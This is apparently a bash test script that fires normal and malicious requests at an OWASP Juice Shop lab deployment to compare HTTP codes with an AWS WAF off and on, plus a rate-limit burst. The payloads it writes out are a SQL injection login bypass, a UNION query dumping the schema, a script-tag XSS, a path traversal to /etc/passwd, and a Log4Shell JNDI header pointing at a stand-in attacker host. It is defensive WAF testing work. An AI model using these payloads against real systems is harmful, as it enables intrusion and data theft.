#!/usr/bin/env bash
# Send normal and malicious requests to Juice Shop and record the HTTP codes.
# 403 = blocked by AWS WAF.
#
# Usage: ./attack.sh before | tee results-before.txt   (WAF off)
#        ./attack.sh after  | tee results-after.txt    (WAF on)
#        ./attack.sh rate   | tee results-rate.txt     (rate-limit test, WAF on)
set -uo pipefail

MODE="${1:?Usage: ./attack.sh before|after|rate}"
URL="$(terraform output -raw app_url)"
BODY="$(mktemp)"

send() {
  local name="$1"; shift
  local code
  code=$(curl -s -o "$BODY" -w "%{http_code}" --max-time 15 "$@")
  local note=""
  [ "$code" = "403" ] && note="BLOCKED by WAF"
  if [ "$name" = "SQLi login bypass" ] && grep -q '"token"' "$BODY"; then
    note="ATTACK WORKED: logged in as admin without a password"
  fi
  printf "%-34s %s  %s\n" "$name" "$code" "$note"
}

echo "Target: $URL"
echo "Mode:   $MODE   ($(date -u '+%Y-%m-%d %H:%M UTC'))"
echo

if [ "$MODE" = "rate" ]; then
  echo "Sending 150 requests as fast as possible (limit is 100 per 5 minutes per IP)..."
  for i in $(seq 1 150); do
    curl -s -o /dev/null -w "%{http_code}\n" --max-time 10 "$URL/"
  done | sort | uniq -c | awk '{printf "  HTTP %s: %s requests\n", $2, $1}'
  echo "If everything is still 200, wait 60 seconds and run this again: the rate"
  echo "rule counts over a window and can take a short time to start blocking."
  rm -f "$BODY"
  exit 0
fi

printf "%-34s %s\n" "Test" "HTTP"
printf "%-34s %s\n" "----" "----"

send "Normal: home page" "$URL/"
send "Normal: product search" --get --data-urlencode "q=apple" "$URL/rest/products/search"

send "SQLi login bypass" -X POST -H "Content-Type: application/json" \
  -d '{"email":"'"'"' OR 1=1--","password":"anything"}' "$URL/rest/user/login"

send "SQLi UNION in search" --get \
  --data-urlencode "q=')) UNION SELECT sql,2,3,4,5,6,7,8,9 FROM sqlite_master--" \
  "$URL/rest/products/search"

send "XSS in search" --get --data-urlencode "q=<script>alert(1)</script>" \
  "$URL/rest/products/search"

send "Path traversal" --path-as-is "$URL/ftp/../../../../etc/passwd"

send "Log4Shell header" -H 'X-Api-Version: ${jndi:ldap://attacker.example/a}' "$URL/"

rm -f "$BODY"
